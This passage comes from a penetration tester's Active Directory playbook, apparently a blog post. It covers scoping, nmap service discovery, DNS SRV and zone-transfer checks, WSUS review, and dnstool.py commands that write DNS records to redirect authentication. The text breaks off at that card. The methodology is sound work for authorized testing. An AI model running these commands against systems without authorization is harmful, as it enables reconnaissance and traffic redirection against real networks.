---
description: >-
  This page was imported from
  https://0ut3r.space/2026/09/25/ad-pentest-playbook/
---

# Active Directory Penetration Testing Playbook

## Active Directory Penetration Testing Playbook

This playbook grew out of my own need for a practical Active Directory field guide that I could use during real penetration tests instead of relying on scattered notes, command collections and memory. Over time, I kept refining it around the way I actually work: establish what access and evidence I have, understand what each result proves, choose the next meaningful branch, and preserve enough context to reproduce the assessment later.

![ad-pentest-playbook](<../.gitbook/assets/ad pentest playbook.webp>)

It is my working Active Directory penetration-testing playbook, shared so other practitioners can use it, adapt it and challenge it. Its starting point is the [Orange Cyberdefense AD mind map, v2025.03](https://orange-cyberdefense.github.io/ocd-mindmaps/img/mindmap_ad_dark_classic_2025.03.excalidraw.svg), combined with technical documentation, public research and lessons learned from hands-on assessments. The mind map provides an excellent map of possibilities, but turning those possibilities into a repeatable assessment requires prerequisites, interpretation, evidence, decision points and cleanup.

The purpose of this playbook is therefore not to provide a sequence of commands to execute mechanically. It turns techniques into decisions: what can I test with the access I currently have, what does the result actually prove, what new capability or evidence does it create, and where should I go next? Equivalent tools are alternatives, not steps to run one after another. Each technique has one primary home; credential handling, reporting and cleanup are shared procedures.

This is a field methodology, not a substitute for operator judgment. The source and syntax review covers the baselines in chapter 34, but it is not a claim that every path was executed on every supported Windows build. Patch state, protocol protections, effective permissions and environment-specific architecture decide applicability. Record the versions and results from your own environment. Appendix D distinguishes operational procedures, prerequisite assessments and intentionally external specialist workflows; this document does not claim exhaustive coverage of every payload in the source mind map.

### Contents <a href="#contents" id="contents"></a>

* [0. How to use this playbook](active-directory-penetration-testing-playbook.md#chapter-0)
* [1. Engagement setup and safe execution](active-directory-penetration-testing-playbook.md#chapter-1)
* [2. Network discovery and service map](active-directory-penetration-testing-playbook.md#chapter-2)
* [3. Domain and Domain Controller discovery](active-directory-penetration-testing-playbook.md#chapter-3)
* [4. SMB posture and anonymous access](active-directory-penetration-testing-playbook.md#chapter-4)
* [5. LDAP and directory baseline](active-directory-penetration-testing-playbook.md#chapter-5)
* [6. Kerberos discovery and credential acquisition](active-directory-penetration-testing-playbook.md#chapter-6)
* [7. Name-resolution poisoning, capture and coercion](active-directory-penetration-testing-playbook.md#chapter-7)
* [8. Authentication relay decision tree](active-directory-penetration-testing-playbook.md#chapter-8)
* [9. Validate every obtained credential](active-directory-penetration-testing-playbook.md#chapter-9)
* [10. BloodHound and graph-based attack-path analysis](active-directory-penetration-testing-playbook.md#chapter-10)
* [11. Shares, SYSVOL and exposed secrets](active-directory-penetration-testing-playbook.md#chapter-11)
* [12. ACL / ACE abuse decision tree](active-directory-penetration-testing-playbook.md#chapter-12)
* [13. Group Policy Objects](active-directory-penetration-testing-playbook.md#chapter-13)
* [14. Kerberos delegation](active-directory-penetration-testing-playbook.md#chapter-14)
* [15. Active Directory Certificate Services](active-directory-penetration-testing-playbook.md#chapter-15)
* [16. SCCM / Configuration Manager](active-directory-penetration-testing-playbook.md#chapter-16)
* [17. MSSQL in an AD attack path](active-directory-penetration-testing-playbook.md#chapter-17)
* [18. LAPS and gMSA](active-directory-penetration-testing-playbook.md#chapter-18)
* [19. Trusts, domains and forest boundaries](active-directory-penetration-testing-playbook.md#chapter-19)
* [20. Host access and lateral movement](active-directory-penetration-testing-playbook.md#chapter-20)
* [21. Local privilege escalation on Windows](active-directory-penetration-testing-playbook.md#chapter-21)
* [22. Credential extraction and sensitive Windows material](active-directory-penetration-testing-playbook.md#chapter-22)
* [23. DPAPI](active-directory-penetration-testing-playbook.md#chapter-23)
* [24. Credential-type routing](active-directory-penetration-testing-playbook.md#chapter-24)
* [25. Remote execution: prove, do not over-execute](active-directory-penetration-testing-playbook.md#chapter-25)
* [26. Domain replication and domain-dominance primitives](active-directory-penetration-testing-playbook.md#chapter-26)
* [27. Ticket forging and persistence](active-directory-penetration-testing-playbook.md#chapter-27)
* [28. Legacy and version-specific vulnerabilities](active-directory-penetration-testing-playbook.md#chapter-28)
* [29. Hash and credential-material cracking](active-directory-penetration-testing-playbook.md#chapter-29)
* [30. What is a finding vs. evidence?](active-directory-penetration-testing-playbook.md#chapter-30)
* [31. Reporting workflow](active-directory-penetration-testing-playbook.md#chapter-31)
* [32. End-to-end operational checklist](active-directory-penetration-testing-playbook.md#chapter-32)
* [33. Quick branch index](active-directory-penetration-testing-playbook.md#chapter-33)
* [34. Tool syntax and source-of-truth policy](active-directory-penetration-testing-playbook.md#chapter-34)
* [Appendix A — Field notebook templates](active-directory-penetration-testing-playbook.md#appendix-a)
* [Appendix B — Cleanup checklist](active-directory-penetration-testing-playbook.md#appendix-b)
* [Appendix C — Reporting prompts](active-directory-penetration-testing-playbook.md#appendix-c)
* [Appendix D — Mind-map coverage](active-directory-penetration-testing-playbook.md#appendix-d)
* [Appendix E — References and maintenance](active-directory-penetration-testing-playbook.md#appendix-e)

### 0. How to use this playbook <a href="#id-0-how-to-use-this-playbook" id="id-0-how-to-use-this-playbook"></a>

The playbook is state-driven. Do not execute every command mechanically. Enter at the state you actually possess and move between states as evidence changes.

| State | Meaning                                              | Typical next chapters |
| ----- | ---------------------------------------------------- | --------------------- |
| S0    | Network access only                                  | 1–8                   |
| S1    | Known domain / DC                                    | 3–8                   |
| S2    | Valid username                                       | 6–8                   |
| S3    | Reusable credential                                  | 9–20                  |
| S4    | Authenticated low-privilege domain principal         | 9–20                  |
| S5    | Interactive host access                              | 20–25                 |
| S6    | Credential material: NT hash/AES/TGT/PFX/DPAPI       | 22–28                 |
| S7    | Attack primitive: ACL/delegation/relay/template/etc. | 12–19, 25–28          |
| S8    | Administrative control of member host                | 22–28                 |
| S9    | Domain/forest control                                | 27–31                 |

#### 0.1 Result taxonomy <a href="#id-0-1-result-taxonomy" id="id-0-1-result-taxonomy"></a>

| Type        | Definition                                                                    | Example                                         |
| ----------- | ----------------------------------------------------------------------------- | ----------------------------------------------- |
| INFORMATION | Context that improves later decisions                                         | Domain SID, CA hostname, password policy        |
| CANDIDATE   | Object or host worth validating                                               | SPN user, non-signing SMB host                  |
| PRIMITIVE   | Capability that can be composed into an attack path                           | WriteDACL, coercion source, relay target        |
| CREDENTIAL  | Authentication secret or offline-verifiable material; record actual usability | Password, NT hash, AES key, PFX, roast artifact |
| ACCESS      | Verified ability to authenticate or execute                                   | SMB admin, WinRM shell                          |
| FINDING     | Material security weakness suitable for reporting                             | ESC1 exploitable by Domain Users                |
| ATTACK PATH | Connected sequence demonstrating impact                                       | Low user → ACL → group → server admin → DA      |

#### 0.2 Minimum evidence record <a href="#id-0-2-minimum-evidence-record" id="id-0-2-minimum-evidence-record"></a>

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
2
3
4
5
6
7
8
9
10
11
12
13
14
15
16
17
18
19
20
21
22
</code></pre></td><td><pre><code>engagement/
  notes.md
  commands.log
  targets.csv
  identities.csv
  credentials.csv
  primitives.csv
  findings.csv
  evidence/
    network/
    relay/
    dns/
    smb/
    ldap/
    kerberos/
    bloodhound/
    adcs/
    sccm/
    mssql/
    hosts/
    screenshots/
    report/
</code></pre></td></tr></tbody></table>

| Field          | Record                                       |
| -------------- | -------------------------------------------- |
| timestamp      | UTC or clearly documented local timezone     |
| operator       | Who executed the step                        |
| source         | Host/VPN/pivot used                          |
| target         | IP/FQDN/object DN                            |
| command        | Exact command or tool action                 |
| tool           | Tool and version                             |
| result         | Minimal raw evidence proving the observation |
| interpretation | Why it matters                               |
| next           | Next branch selected                         |
| finding\_id    | Blank until promoted to a finding            |

#### 0.3 Credential handling <a href="#id-0-3-credential-handling" id="id-0-3-credential-handling"></a>

* Prefer interactive secret entry, protected credential files or credential caches when supported. Quoting a password prevents shell interpretation; it does not hide the password from process arguments, transcripts or tool logs. Expanding an environment variable into an argument does not remove that exposure.
* Keep cleartext passwords, NT hashes, Kerberos caches and PFX files in an encrypted evidence location with least-privilege permissions.
* Do not reuse captured credentials outside scope. Record first use and each target on which the credential was validated.
* Treat machine-account keys, DPAPI keys, certificates and Kerberos tickets as credentials even when they are not passwords.
* When a credential unlocks a new identity or privilege tier, create a new row in the identity/credential inventory before continuing.

#### 0.4 Core decision loop <a href="#id-0-4-core-decision-loop" id="id-0-4-core-decision-loop"></a>

| Current evidence                              | Next action                                                                                                                |
| --------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------- |
| No domain/DC known                            | Discover services, DNS namespace and DCs.                                                                                  |
| Domain/DC known, no credential                | Test anonymous access and Kerberos discovery.                                                                              |
| Username known                                | Check AS-REP; establish effective lockout policy before any spray.                                                         |
| Credential obtained                           | Validate once, map its rights, then select independent LDAP, shares, ACL, delegation, AD CS, SCCM, SQL and trust branches. |
| Host access obtained                          | Inspect current token, local boundaries, accessible secrets and relevant sessions.                                         |
| Writable object or relay/delegation primitive | Validate prerequisites, prove the smallest useful consequence, then return with the resulting identity/access.             |
| Domain/forest control established             | Record impact, validate remaining agreed boundaries and move to cleanup/reporting.                                         |
| Branch did not yield access                   | Distinguish a tested control from a tool error, missing prerequisite or untested path.                                     |

#### 0.5 Reading technique cards <a href="#id-0-5-reading-technique-cards" id="id-0-5-reading-technique-cards"></a>

`Entry state` refers to S0–S9 above. States describe available capabilities, not a compulsory linear progression. `Status` describes whether a technique is current or a retained legacy exposure. `Result type` is the expected useful output, not a claim that every execution succeeds.

Every executed card inherits the evidence fields in section 0.2. Additional evidence lists identify technique-specific artifacts. A failed command is not a negative security result: classify it as `BLOCKED` or `INCONCLUSIVE` until authentication, reachability and tool compatibility have been separated from the control being assessed.

#### 0.6 Command conventions and environment <a href="#id-0-6-command-conventions-and-environment" id="id-0-6-command-conventions-and-environment"></a>

* Replace every `<placeholder>` before execution. Angle brackets are documentation notation, not literal shell input.
* Linux examples use Bash; Windows examples use Windows PowerShell unless stated otherwise. PowerShell cmdlets require the corresponding modules. Import `ActiveDirectory` for AD cmdlets and the `AD:` drive; load the reviewed PowerView script before PowerView functions.
* Quote substituted identities, passwords, DNs, paths and names containing `$`. A literal single quote inside a value needs shell-specific handling; prefer a prompt instead of improvising escapes.
* `impacket-*` names follow distribution packaging such as Kali. Upstream/pip installations may expose `getST.py`, `secretsdump.py` and other example script names instead. The option semantics belong to the installed Impacket release.
* Resolve DC/service FQDNs through the assessment DNS view. Use actual service hostnames for Kerberos SPNs. Confirm clock offset before troubleshooting Kerberos. Do not change a production clock to make a test work.
* LDAP simple bind carrying a password uses verified TLS: `ldaps://` or mandatory StartTLS with `-ZZ`. Install the environment’s CA chain in the test client. Do not use disabled certificate validation as the normal recipe. Anonymous RootDSE queries do not send a password.
* Global Catalog searches, paged LDAP results, nested memberships and protected accounts can differ from a single-domain query. Record the naming context and collection scope.
* For PowerShell group names, account for OS/domain localization. Prefer known SIDs or resolved DNs when a display name is not stable.

Prepare the working directories on an encrypted assessment volume. These permissions restrict local access; they do not provide encryption.

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
2
3
</code></pre></td><td><pre><code>umask 077
mkdir -p engagement/evidence/{network,relay,dns,smb,ldap,kerberos,bloodhound,adcs,sccm,mssql,hosts,screenshots,report}
cd engagement
</code></pre></td></tr></tbody></table>

All relative evidence paths below are relative to `engagement/`. Keep raw secret-bearing output separate from redacted notes and report exports.

### 1. Engagement setup and safe execution <a href="#id-1-engagement-setup-and-safe-execution" id="id-1-engagement-setup-and-safe-execution"></a>

Before touching the environment, capture scope boundaries, permitted credential attacks, permitted coercion/relay, allowed exploitation, prohibited production systems, maintenance windows, and stop conditions. The same technical path can be safe read-only enumeration or a disruptive exploit depending on how it is executed.

| Action                                  | Default                                                     |
| --------------------------------------- | ----------------------------------------------------------- |
| Read-only LDAP/SMB/Kerberos enumeration | Usually low impact                                          |
| Password spraying                       | Explicit lockout-aware approval                             |
| Poisoning / MITM                        | Explicit network approval                                   |
| Coercion / relay                        | Explicit approval and target allow-list                     |
| Remote execution                        | Only after access is authorized to be proven                |
| Credential dumping                      | Only when necessary to prove impact                         |
| Domain replication / DCSync             | High-impact; explicit approval                              |
| Persistence                             | Normally demonstrate capability without leaving persistence |
| Legacy RCE CVEs                         | Validate version/config first; exploit only if required     |

#### 1.1 Execution controls and rollback <a href="#id-1-1-execution-controls-and-rollback" id="id-1-1-execution-controls-and-rollback"></a>

Scope authorization applies to the whole playbook; card prerequisites list the additional technical conditions. Agree which activities may modify directory objects, trigger authentication, execute code or collect secrets before selecting those branches.

For each modification, preserve the original object/value, identify a restoration method, perform one scoped change and verify restoration. Do not overwrite a concurrent administrator change during cleanup. Revoking a test certificate, deleting a local PFX and invalidating already issued Kerberos tickets are different operations; restoring an ACL does not retract credentials already obtained.

Risk labels concern operational impact, not finding severity: `LOW` is bounded discovery/read activity, `MEDIUM` includes broad collection or active authentication triggering, and `HIGH` includes privileged secret collection, execution or sensitive writes. Record the actual change and secret exposure separately. Read-only does not mean invisible, load-free or harmless to confidentiality.

Share enumeration may probe write access. Use NetExec `--no-write-check` for a strictly non-writing inventory; a skipped write check is not proof that write access is denied. Automatic host-wide collectors may touch systems beyond the original DC; restrict their target set to scope.

Before interpreting any negative result, check target reachability, authentication identity, DNS/SPN, time, permissions, protocol restrictions and tool errors. Do not record `PASS` for a technique that was never exercised.

### 2. Network discovery and service map <a href="#id-2-network-discovery-and-service-map" id="id-2-network-discovery-and-service-map"></a>

#### AD-NET-01 — Host discovery and TCP service inventory <a href="#ad-net-01-host-discovery-and-tcp-service-inventory" id="ad-net-01-host-discovery-and-tcp-service-inventory"></a>

**Status:** `CURRENT`

**Entry state:** S0\
**Result type:** `INFORMATION`\
**Risk of execution:** `LOW`

**Goal**

Identify live systems and the AD-relevant service surface without assuming that only DCs matter.

**Prerequisites**

Reachable in-scope network ranges and an approved target/rate list. SYN scans (`-sS`) require raw-packet privileges; use TCP connect scanning (`-sT`) when unavailable.

**Commands**

_Host discovery_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nmap -sn '&#x3C;CIDR>' -oA evidence/network/ping
</code></pre></td></tr></tbody></table>

_Targeted AD ports_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nmap -Pn -sV -p 53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,5986,9389 '&#x3C;CIDR>' -oA evidence/network/ad-ports
</code></pre></td></tr></tbody></table>

_Full TCP scan for selected hosts_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nmap -Pn -sS -p- --max-rate '&#x3C;approved_rate>' '&#x3C;IP>' -oA 'evidence/network/full-&#x3C;host>'
</code></pre></td></tr></tbody></table>

TCP inventory does not cover AD-relevant UDP services. On selected hosts, add a bounded UDP pass where required:

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nmap -Pn -sU -sV -p 53,88,123,137,138,389,464 '&#x3C;selected_host>' -oA evidence/network/ad-udp
</code></pre></td></tr></tbody></table>

`-sU` needs raw-packet privileges. UDP `open|filtered` is inconclusive; correlate application responses. PXE/TFTP and SQL Browser discovery require their own UDP ports and network context. `--min-rate` is a requested minimum, not a load ceiling; use an explicit approved ceiling such as `--max-rate` when the objective is to limit traffic.

**Parameters**

| Parameter | Meaning                                                                                                          |
| --------- | ---------------------------------------------------------------------------------------------------------------- |
| -sn       | Host discovery without a port scan.                                                                              |
| -Pn       | Skip host discovery and treat targets as online.                                                                 |
| -sV       | Probe open ports for service/version information.                                                                |
| -p        | Explicit port list or range.                                                                                     |
| -oA       | Write normal, XML and grepable outputs.                                                                          |
| –max-rate | Requested packet-rate ceiling for supported scan phases; it is not a universal cap on every later service probe. |

**Interpretation**

A reachable host and exposed service become inventory facts. AD-relevant ports suggest roles but do not prove them; correlate DNS, LDAP and SMB metadata.

**If unsuccessful**

No response may mean filtering or host discovery controls rather than absence. Use scoped `-Pn` checks and pivot visibility before marking unreachable.

**Additional evidence**

* IP/FQDN mapping
* open ports
* service banners/build information
* scan source and timing
* nmap XML for later correlation

**Finding logic**

Open AD services are normally inventory, not findings. Unexpected management interfaces, legacy protocols or externally exposed services can become findings.

**Next**

* [AD-DNS-01](active-directory-penetration-testing-playbook.md#ad-dns-01) — locate the domain and DCs
* [AD-SMB-01](active-directory-penetration-testing-playbook.md#ad-smb-01) — SMB posture
* [AD-LDAP-01](active-directory-penetration-testing-playbook.md#ad-ldap-01) — RootDSE/LDAP posture

**Alternative branch**

* Confirm routing/VPN/pivot
* Check ARP on local segment
* Use known scope hostnames and DNS if provided

#### AD-SVC-01 — Adjacent enterprise services and management-surface triage <a href="#ad-svc-01-adjacent-enterprise-services-and-management-surface-triage" id="ad-svc-01-adjacent-enterprise-services-and-management-surface-triage"></a>

**Status:** `CURRENT`

**Entry state:** S0–S1\
**Result type:** `CANDIDATE`\
**Risk of execution:** `LOW`

**Goal**

Identify non-AD services that commonly hold domain credentials, administer large parts of the estate, or provide a bridge back into Active Directory. Product discovery is a prioritization step, not proof of a vulnerability.

**Prerequisites**

Discovered in-scope systems; application testing boundaries established for adjacent products.

**Commands**

_Common management/application ports_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nmap -Pn -sV -p 80,443,1099,1433,3306,5432,8000,8080,8443,9392,5985,5986 '&#x3C;CIDR>' -oA evidence/network/adjacent-services
</code></pre></td></tr></tbody></table>

_HTTP titles and headers on discovered web services_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nmap -Pn -p 80,443,8000,8080,8443 --script http-title,http-headers '&#x3C;targets>' -oA evidence/network/http-surfaces
</code></pre></td></tr></tbody></table>

**What to prioritize**

| Surface                                            | Why it matters to AD testing                                                                                                      | Next decision                                                                                                                                         |
| -------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------- |
| Exchange / OWA / ECP / EWS / Autodiscover          | Domain-integrated authentication, privileged service relationships and historically important relay/version-specific paths        | Identify exact build, patch state and enabled interfaces before any Exchange-specific test                                                            |
| Backup platforms such as Veeam                     | Backup infrastructure frequently has broad server access and sensitive service credentials                                        | Map administrative boundary and product/version; assess application security only if explicitly in scope                                              |
| Helpdesk / asset-management platforms such as GLPI | May integrate with LDAP, store service credentials or provide privileged workflows                                                | Review authentication/integration and application-specific exposure separately                                                                        |
| MSSQL / database services                          | Integrated authentication, service accounts, impersonation and linked servers can form AD attack paths                            | [AD-MSSQL-01](active-directory-penetration-testing-playbook.md#ad-mssql-01)                                                                           |
| Tomcat / JBoss and other Java application servers  | Management interfaces or vulnerable deployed applications can yield a host foothold                                               | Identify exact product/application/version; do not infer vulnerability from a banner                                                                  |
| Java RMI / serialized-object services              | A reachable RMI/serialization surface is only a candidate until the actual exposed object/input path is known                     | Perform application-specific validation only when in scope                                                                                            |
| Log4j-based applications                           | Log4Shell applies to affected application/library versions plus a reachable attacker-controlled lookup path, not to a port number | Establish application/version and reachable input before testing                                                                                      |
| PXE / SCCM                                         | May expose deployment material or management-plane attack paths                                                                   | [AD-SCCM-01](active-directory-penetration-testing-playbook.md#ad-sccm-01) / [AD-SCCM-02](active-directory-penetration-testing-playbook.md#ad-sccm-02) |

**Interpretation**

A discovered service becomes a candidate to map to a product, version, authentication model, administrative boundary and known security posture. It is not automatically a finding and it does not justify running an exploit based only on a banner.

**If unsuccessful**

No adjacent service was identified through the tested ports and inventory. Do not expand scanning outside scope solely to find an application foothold.

**Additional evidence**

* host/FQDN and port
* product and version when reliably identified
* authentication method
* domain/service identity if observable
* administrative role or trust boundary
* application-specific scope decision

**Finding logic**

Report the actual application weakness, exposed credential, excessive privilege or outdated vulnerable build. The mere presence of Exchange, Veeam, GLPI, Java, a database or another management platform is not a finding.

**Next**

* Route MSSQL to [AD-MSSQL-01](active-directory-penetration-testing-playbook.md#ad-mssql-01).
* Route SCCM/PXE to [AD-SCCM-01](active-directory-penetration-testing-playbook.md#ad-sccm-01).
* For other products, perform a separate version/configuration assessment within the approved application scope and return any obtained credential through [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01).

#### AD-WSUS-01 — WSUS update trust and transport assessment <a href="#ad-wsus-01-wsus-update-trust-and-transport-assessment" id="ad-wsus-01-wsus-update-trust-and-transport-assessment"></a>

**Status:** `CURRENT`

**Entry state:** S4–S5

**Result type:** `CANDIDATE`

**Risk of execution:** `LOW` for configuration review

**Goal and prerequisites**

Identify the configured update authority and who can change it. Use a joined Windows endpoint or a reviewed GPO export; separately obtain WSUS-server configuration when that server is in scope.

**Commands — client policy**

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
2
</code></pre></td><td><pre><code>Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate' -ErrorAction SilentlyContinue | Select-Object WUServer,WUStatusServer,UpdateServiceUrlAlternate,AcceptTrustedPublisherCerts
Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU' -ErrorAction SilentlyContinue | Select-Object UseWUServer
</code></pre></td></tr></tbody></table>

**Validation**

* Resolve the configured update host and identify HTTP versus HTTPS, certificate trust and applicable client policy. Missing registry values can mean a different update-management arrangement; they are not a secure/insecure verdict.
* Map GPO write/link rights, WSUS administration, publishing/approval permissions and server-local administration. Check which controls prevent an unintended principal from changing update source or approved content.
* For a server-certificate path such as ESC17, validate the entire chain: enrollable server-authentication certificate, target name, trusted issuer, traffic-redirection capability and affected update-client/service behavior. A server-authentication certificate alone is not domain compromise.
* Record the boundary and prerequisites. Do not change clients’ update source, publish updates or trigger installations as a default discovery test.

**Evidence and next**

Record effective policy source, update endpoints, transport/certificate observations and the controlling identities. Route GPO control to [AD-GPO-01](active-directory-penetration-testing-playbook.md#ad-gpo-01) and PKI conditions to chapter 15. A live update-execution proof is a separate change-controlled specialist workflow; record that limitation rather than marking it completed.

**References**

* [Microsoft: configuring WSUS clients](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/4-configure-group-policy-settings-for-automatic-updates)
* [Certipy ESC17](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)

### 3. Domain and Domain Controller discovery <a href="#id-3-domain-and-domain-controller-discovery" id="id-3-domain-and-domain-controller-discovery"></a>

#### AD-DNS-01 — Discover AD DNS namespace and DCs through SRV records <a href="#ad-dns-01-discover-ad-dns-namespace-and-dcs-through-srv-records" id="ad-dns-01-discover-ad-dns-namespace-and-dcs-through-srv-records"></a>

**Status:** `CURRENT`

**Entry state:** S0–S1\
**Result type:** `INFORMATION`\
**Risk of execution:** `LOW`

**Goal**

Identify the AD DNS domain, KDCs, LDAP servers and Global Catalog using the discovery mechanism Windows clients use.

**Prerequisites**

A candidate domain suffix and a resolver with the internal DNS view. Add `@<dns_server>` to dig when the system resolver is unsuitable.

**Commands**

_DC LDAP SRV_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>dig +short SRV '_ldap._tcp.dc._msdcs.&#x3C;domain>'
</code></pre></td></tr></tbody></table>

_Kerberos SRV_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>dig +short SRV '_kerberos._tcp.&#x3C;domain>'
</code></pre></td></tr></tbody></table>

_Global Catalog_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>dig +short SRV '_gc._tcp.&#x3C;forest-root>'
</code></pre></td></tr></tbody></table>

_Resolver view_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>resolvectl status
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                                                        |
| --------- | ------------------------------------------------------------------------------ |
| +short    | Return concise DNS answer data.                                                |
| SRV       | Request service-location records containing priority, weight, port and target. |

**Interpretation**

SRV targets identify authoritative DC/KDC/GC candidates and give canonical hostnames required by Kerberos. Record every DC; do not test only one.

**If unsuccessful**

An empty answer can mean the wrong DNS suffix/resolver or blocked DNS. Inspect DHCP/VPN DNS settings, reverse DNS and any provided hostnames.

**Additional evidence**

* AD DNS domain
* DC FQDN/IP
* KDC FQDN/IP
* GC FQDN/IP
* DNS server used

**Next**

* [AD-DNS-02](active-directory-penetration-testing-playbook.md#ad-dns-02) — zone transfer and DNS posture
* [AD-SMB-01](active-directory-penetration-testing-playbook.md#ad-smb-01) — identify host/domain metadata
* [AD-LDAP-01](active-directory-penetration-testing-playbook.md#ad-ldap-01) — RootDSE

**Alternative branch**

* Inspect DHCP/VPN configuration
* Query PTR records for likely DC IPs
* Use SMB/LDAP metadata from discovered servers

#### AD-DNS-02 — DNS zone transfer and AD-integrated DNS exposure <a href="#ad-dns-02-dns-zone-transfer-and-ad-integrated-dns-exposure" id="ad-dns-02-dns-zone-transfer-and-ad-integrated-dns-exposure"></a>

**Status:** `CURRENT`

**Entry state:** S1; S3–S4 for authenticated enumeration\
**Result type:** `CANDIDATE`\
**Risk of execution:** `LOW`

**Goal**

Check whether authoritative DNS allows unintended zone transfer and whether authenticated AD-integrated DNS enumeration exposes useful host/service records.

**Prerequisites**

An authoritative DNS server and zone; a valid domain identity for AD-integrated DNS enumeration.

**Commands**

_AXFR_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>dig AXFR '&#x3C;domain>' '@&#x3C;dns_server>'
</code></pre></td></tr></tbody></table>

_Authenticated AD DNS enumeration_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>adidnsdump -u '&#x3C;domain>\&#x3C;user>' -p '&#x3C;password>' --dns-tcp '&#x3C;dc_fqdn>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                     |
| --------- | ------------------------------------------- |
| AXFR      | Request a full DNS zone transfer.           |
| @server   | Send the query to the selected DNS server.  |
| –dns-tcp  | Use DNS over TCP in adidnsdump when needed. |

**Interpretation**

A successful unauthorized AXFR is normally reportable information disclosure. Authenticated DNS data is expected but feeds host/service discovery and attack-path analysis.

**If unsuccessful**

AXFR refusal is the expected hardened state. Continue with SRV and authenticated AD DNS enumeration if credentials become available.

**Finding logic**

Unauthenticated zone transfer of internal AD zones is normally a finding. Ordinary authenticated AD DNS reads are not.

**Next**

* Add discovered hosts/services to target inventory
* Look for management, CA, SCCM, SQL and legacy systems

**Alternative branch**

* Continue SMB/LDAP/Kerberos discovery

#### AD-DNS-03 — AD-integrated DNS write permissions and controlled-record validation <a href="#ad-dns-03-ad-integrated-dns-write-permissions-and-controlled-record-validation" id="ad-dns-03-ad-integrated-dns-write-permissions-and-controlled-record-validation"></a>

**Status:** `CURRENT`

**Entry state:** S4 or S7\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `LOW` for query / `MEDIUM` for controlled write

**Goal**

Determine whether the current principal can create or modify records in AD-integrated DNS. A writable DNS node can become an authentication-redirection primitive and may compose with NTLM/Kerberos relay paths, but ordinary authenticated DNS read access is not a finding.

**Prerequisites**

A domain identity, the exact AD DNS partition/zone and an engagement-owned test name. Read the current node and preserve its state before any write.

**Commands**

_Read/query a candidate record with krbrelayx `dnstool.py`_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>python3 dnstool.py '&#x3C;dc_fqdn>' -u '&#x3C;DOMAIN>\&#x3C;user>' -p '&#x3C;password>' --zone '&#x3C;domain>' -r '&#x3C;record_fqdn>' -a query
</code></pre></td></tr></tbody></table>

_List DNS zones without modification_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>python3 dnstool.py '&#x3C;dc_fqdn>' -u '&#x3C;DOMAIN>\&#x3C;user>' -p '&#x3C;password>' --print-zones
</code></pre></td></tr></tbody></table>

_Controlled write proof — use a unique engagement-owned hostname and remove it immediately after validation_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>python3 dnstool.py '&#x3C;dc_fqdn>' -u '&#x3C;DOMAIN>\&#x3C;user>' -p '&#x3C;password>' --zone '&#x3C;domain>' -r '&#x3C;test_record_fqdn>' -a add -d '&#x3C;operator_controlled_ip>'
</code></pre></td></tr></tbody></table>

_Cleanup_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>python3 dnstool.py '&#x3C;dc_fqdn>' -u '&#x3C;DOMAIN>\&#x3C;user>' -p '&#x3C;password>' --zone '&#x3C;domain>' -r '&#x3C;test_record_fqdn>' -a ldapdelete
</code></pre></td></tr></tbody></table>

**Parameters**

